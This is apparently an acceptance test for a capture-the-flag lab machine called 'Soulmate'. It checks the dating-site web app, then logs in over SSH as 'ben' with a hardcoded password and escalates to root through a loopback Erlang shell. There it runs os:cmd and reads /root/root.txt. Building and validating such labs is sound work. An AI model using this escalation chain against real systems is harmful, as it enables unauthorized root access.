#!/usr/bin/env python3
from __future__ import annotations
import base64
import os
import re
import secrets
import time
import paramiko
import requests

TARGET = os.environ.get("TARGET_HOST", "soulmate")
BASE = os.environ.get("BASE_URL", "http://" + TARGET)
SITE_HOST = "soulmate.trytopwn.test"
SSH_PORT = int(os.environ.get("SSH_PORT", "22"))
BEN_PASSWORD = "HouseH0ldings998"
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
CI_USERNAME = os.environ.get("CI_TEST_USERNAME", "ci_" + secrets.token_hex(4))
CI_PASSWORD = os.environ.get("CI_TEST_PASSWORD", "CoreE2E-" + secrets.token_urlsafe(12))


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


def token_from(response: requests.Response) -> str:
    match = re.search(r'name="csrf_token" value="([^"]+)"', response.text)
    if not match:
        raise AssertionError("CSRF token not present in rendered form")
    return match.group(1)


def web_business_flow() -> None:
    session = requests.Session()
    headers = {"Host": SITE_HOST}
    response = session.get(BASE + "/", headers=headers, timeout=10)
    check(response.status_code == 200 and "Meet someone" in response.text,
          "Nginx serves the Soulmate homepage")
    dashboard_probe = session.get(BASE + "/dashboard.php", headers=headers, allow_redirects=False, timeout=10)
    check(dashboard_probe.status_code in (302, 303) and dashboard_probe.headers.get("Location", "").startswith("/login"),
          "dashboard requires an authenticated session")

    response = session.get(BASE + "/register.php", headers=headers, timeout=10)
    check(response.status_code == 200, "registration page is reachable")
    csrf = token_from(response)
    response = session.post(
        BASE + "/register.php", headers=headers,
        data={"csrf_token": csrf, "username": CI_USERNAME,
              "name": "CI Soulmate", "password": CI_PASSWORD},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code in (302, 303) and response.headers.get("Location", "").startswith("/login"),
          "registration creates an account and returns the user to sign in")

    response = session.get(BASE + "/login", headers=headers, timeout=10)
    response = session.post(
        BASE + "/login.php", headers=headers,
        data={"csrf_token": token_from(response), "username": CI_USERNAME, "password": CI_PASSWORD},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code in (302, 303), "newly registered account can sign in")

    response = session.get(BASE + "/dashboard.php", headers=headers, timeout=10)
    check(response.status_code == 200 and "Welcome back" in response.text and "CI Soulmate" in response.text,
          "authenticated dashboard shows the account summary")

    response = session.get(BASE + "/profile.php", headers=headers, timeout=10)
    check(response.status_code == 200 and "CI Soulmate" in response.text,
          "authenticated profile page is rendered")

    tiny_png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVQIHWP4z8DwHwAFgAI/ScL/nQAAAABJRU5ErkJggg=="
    )
    response = session.post(
        BASE + "/profile.php", headers=headers,
        data={"csrf_token": token_from(response), "name": "CI Soulmate Updated",
              "bio": "A persistent profile from the automated acceptance test.",
              "interests": "testing, security", "phone": ""},
        files={"profile_pic": ("avatar.png", tiny_png, "image/png")},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code in (302, 303), "profile update and image upload are accepted")

    response = session.get(BASE + "/profile.php", headers=headers, timeout=10)
    check(response.status_code == 200 and "CI Soulmate Updated" in response.text,
          "profile fields persist after redirect")
    image_match = re.search(r'src="/(assets/images/profiles/[A-Za-z0-9._-]+)"', response.text)
    check(image_match is not None, "profile page renders the stored profile image")
    image_response = session.get(BASE + "/" + image_match.group(1), headers=headers, timeout=10)
    check(image_response.status_code == 200 and image_response.content == tiny_png,
          "uploaded image bytes are persisted and served unchanged")

    invalid = session.post(
        BASE + "/profile.php", headers=headers,
        data={"csrf_token": token_from(response), "name": "CI Soulmate Updated",
              "bio": "A persistent profile from the automated acceptance test.",
              "interests": "testing, security", "phone": ""},
        files={"profile_pic": ("not-image.txt", b"not an image", "text/plain")},
        timeout=10,
    )
    check(invalid.status_code == 200 and "Only JPEG, PNG, GIF and WebP" in invalid.text,
          "invalid profile-image content is rejected")

    response = session.get(BASE + "/", headers=headers, timeout=10)
    check("Meet someone" in response.text and "CI Soulmate Updated" not in response.text,
          "public landing page does not expose private member profile details")

    profile = session.get(BASE + "/profile.php", headers=headers, timeout=10)
    response = session.post(
        BASE + "/logout.php", headers=headers,
        data={"csrf_token": token_from(profile)},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code in (302, 303), "logout invalidates the application session")
    response = session.get(BASE + "/profile.php", headers=headers, allow_redirects=False, timeout=10)
    check(response.status_code in (302, 303), "protected profile redirects after logout")
    response = session.get(BASE + "/dashboard.php", headers=headers, allow_redirects=False, timeout=10)
    check(response.status_code in (302, 303), "protected dashboard redirects after logout")

    response = session.get(BASE + "/login.php", headers=headers, timeout=10)
    response = session.post(
        BASE + "/login.php", headers=headers,
        data={"csrf_token": token_from(response), "username": CI_USERNAME,
              "password": "wrong-password"},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code == 200 and "not recognised" in response.text,
          "invalid credentials are rejected")

    response = session.get(BASE + "/login.php", headers=headers, timeout=10)
    response = session.post(
        BASE + "/login.php", headers=headers,
        data={"csrf_token": token_from(response), "username": CI_USERNAME,
              "password": CI_PASSWORD},
        allow_redirects=False, timeout=10,
    )
    check(response.status_code in (302, 303), "registered user can sign in again after logout")


def openssh_user_flow() -> paramiko.SSHClient:
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        TARGET, port=SSH_PORT, username="ben", password=BEN_PASSWORD,
        allow_agent=False, look_for_keys=False, timeout=10,
        banner_timeout=10, auth_timeout=10,
    )
    _stdin, stdout, stderr = ssh.exec_command("id -un && cat /home/ben/user.txt", timeout=10)
    result = stdout.read().decode("utf-8", "replace")
    error = stderr.read().decode("utf-8", "replace")
    check("ben" in result.splitlines(), "OpenSSH authenticates the intended ben account")
    check(EXPECTED_USER in result, "User Flag is readable after the ben SSH foothold")
    check(not error, "ben SSH command completed without an SSH transport error")

    _stdin, stdout, stderr = ssh.exec_command("cat /root/root.txt", timeout=10)
    denied = (stdout.read() + stderr.read()).decode("utf-8", "replace")
    check(EXPECTED_ROOT not in denied and "Permission denied" in denied,
          "ben cannot read the Root Flag through the ordinary shell")
    return ssh


def recv_erlang_prompt(channel: paramiko.Channel, timeout: float = 12.0) -> bytes:
    data = bytearray()
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if channel.recv_ready():
            data.extend(channel.recv(65535))
            if re.search(rb"\)\d+>\s*$", data):
                return bytes(data)
        else:
            time.sleep(0.05)
    raise TimeoutError("Erlang Shell prompt not received: " + bytes(data).decode("utf-8", "replace"))


def erlang_root_flow(outer: paramiko.SSHClient) -> None:
    transport = outer.get_transport()
    if transport is None or not transport.is_active():
        raise RuntimeError("OpenSSH transport is not active")
    forwarded = transport.open_channel(
        "direct-tcpip", ("127.0.0.1", 2222), ("127.0.0.1", 0), timeout=10
    )
    inner = paramiko.SSHClient()
    inner.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        inner.connect(
            "127.0.0.1", port=2222, username="ben", password=BEN_PASSWORD,
            sock=forwarded, allow_agent=False, look_for_keys=False,
            timeout=10, banner_timeout=10, auth_timeout=10,
        )
        shell = inner.invoke_shell()
        banner = recv_erlang_prompt(shell)
        check(b"Eshell" in banner or b"ssh_runner@" in banner,
              "loopback TCP/2222 provides the real Erlang Shell")

        shell.send('os:cmd("id").\n')
        identity = recv_erlang_prompt(shell)
        check(b"uid=0(root)" in identity,
              "Erlang Shell commands execute inside the root-owned daemon")

        shell.send('file:read_file("/root/root.txt").\n')
        root_output = recv_erlang_prompt(shell)
        check(EXPECTED_ROOT.encode() in root_output,
              "Root Flag is readable through the real Erlang file API")
        shell.close()
    finally:
        inner.close()
        forwarded.close()


def main() -> None:
    web_business_flow()
    outer = openssh_user_flow()
    try:
        erlang_root_flow(outer)
    finally:
        outer.close()
    print(
        "Soulmate core acceptance passed: PHP business, OpenSSH User and Erlang Root. "
        "CrushFTP authentication/VFS/Web-to-Root acceptance remains gated on the authorized vendor archive.",
        flush=True,
    )


if __name__ == "__main__":
    main()
